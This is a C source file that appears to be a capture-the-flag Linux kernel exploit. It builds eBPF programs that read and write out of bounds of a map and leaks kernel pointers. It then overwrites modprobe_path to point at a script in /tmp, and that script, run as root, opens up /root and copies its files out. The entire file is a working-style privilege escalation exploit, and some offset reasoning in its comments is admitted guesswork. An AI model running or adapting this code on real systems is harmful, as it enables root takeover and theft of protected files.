#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

/*
 * Strategy: Calculate physmap offset from heap pointer.
 * The kernel .data is also in physmap at a calculable offset.
 *
 * From previous crash: kbase = actual_base = 0xffffffff81000000 + KASLR_offset
 * modprobe_path is at kbase + 0x10be1e0
 *
 * In physmap: kernel starts at physical address ~0x1000000 (16MB)
 * So modprobe_path physical = 0x1000000 + 0x10be1e0 = 0x20be1e0
 *
 * If our heap is at physmap offset X, then:
 * offset to modprobe = 0x20be1e0 - X
 */

int main() {
    setbuf(stdout, NULL);
    printf("=== PWN ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] map: %d\n", mfd);

    /* Setup trigger */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Scan\n");

    /* Get heap pointer to estimate our physical location */
    uint64_t heap = arb_read(-1024);
    printf("[+] heap: 0x%lx\n", heap);

    /* Get kernel pointer for kbase estimation */
    uint64_t kptr = 0;
    for (int64_t off = -0x200; off < 0x100; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 32) == 0xffffffff) {
            kptr = v;
            printf("[+] kptr @%ld: 0x%lx\n", off, v);
            break;
        }
    }

    if (!heap || !kptr) {
        printf("[-] Missing ptrs\n");
        return 1;
    }

    /*
     * Calculate kernel base from kptr.
     * The kptr at -248 points to somewhere in kernel.
     * Common pattern: it's array_map_ops or similar in .rodata/.data
     *
     * From analysis: kptr = kbase + 0xca1d9a0 (varies with KASLR alignment)
     * Let's align and search.
     */
    uint64_t kbase_guess = (kptr - 0xa00000) & ~0x1fffffULL;
    printf("[*] kbase guess: 0x%lx\n", kbase_guess);

    /*
     * Key insight: the physmap provides linear mapping.
     * Our heap ptr low bits give us a hint about physical offset.
     * Assuming physmap_base is aligned to some power of 2.
     *
     * Let's try: calculate offset in physmap.
     * heap = physmap_base + our_phys
     * We want: physmap_base + kernel_phys + modprobe_off
     *
     * Kernel physical base is typically 0x1000000 (16MB) or 0x0.
     * With KASLR kernel offset = kbase - 0xffffffff81000000
     * kernel_phys ~= 0x1000000 + kaslr_phys_offset
     */

    /* Try the simple calculation:
     * modprobe_path = kbase + 0x10be1e0
     * If we're in same physmap range, offset should work */

    /* Extract physical offset from heap address */
    /* Assuming heap = 0xffffa229013ceXXX, the 013ceXXX part is the offset within physmap */
    uint64_t our_physmap_off = heap & 0xffffffffffULL;
    printf("[*] Our physmap offset: 0x%lx\n", our_physmap_off);

    /* Kernel physical offset:
     * kbase - page_offset_base should give physical, but we don't know page_offset_base
     * Alternative: kernel is loaded at phys ~0x1000000, KASLR adds 2MB-aligned offset
     * KASLR offset from crash was 0xce00000, so kernel phys might be at 0x1000000 + 0xce00000 - 0x1000000 = 0xce00000
     * Wait that doesn't make sense...
     *
     * Let me try: KASLR offset is added to virtual, not physical.
     * kernel_phys_base is usually constant at ~0x1000000
     * modprobe phys = kernel_phys_base + 0x10be1e0 = 0x1000000 + 0x10be1e0 = 0x20be1e0
     */

    uint64_t modprobe_phys_guess = 0x1000000 + 0x10be1e0; /* 0x20be1e0 */

    /* Calculate offset from our location */
    int64_t mp_off = (int64_t)(modprobe_phys_guess - our_physmap_off);
    printf("[*] modprobe phys: 0x%lx\n", modprobe_phys_guess);
    printf("[*] Expected offset: %ld (0x%lx)\n", mp_off, (uint64_t)mp_off);

    /* Search around this offset */
    printf("[*] Searching...\n");
    int found = 0;

    /* Try the calculated offset first */
    for (int64_t delta = -0x1000000; delta <= 0x1000000 && !found; delta += 0x1000) {
        int64_t try_off = mp_off + delta;
        uint64_t val = arb_read(try_off);
        char *c = (char*)&val;

        if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
            /* Potential path */
            if ((c[1] == 's' && c[2] == 'b') || (c[1] == 'u' && c[2] == 's')) {
                printf("[+] FOUND @off=%ld (d=%ld): \"%.8s\"\n", try_off, delta, c);
                arb_write(try_off, 0x0000782f706d742fULL); /* /tmp/x */
                printf("[*] Trigger\n");
                system("/tmp/pwn 2>/dev/null");
                sleep(1);
                printf("[*] Flag:\n");
                system("cat /tmp/f 2>/dev/null");
                system("cat /root/* 2>/dev/null");
                found = 1;
            }
        }

        /* Progress every 1MB */
        if (!found && delta != 0 && delta % 0x100000 == 0) {
            printf("[*] %+ldMB...\n", delta / 0x100000);
        }
    }

    if (!found) {
        printf("[-] Not found in range\n");
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'Nope'");
    close(mfd);
    return 0;
}
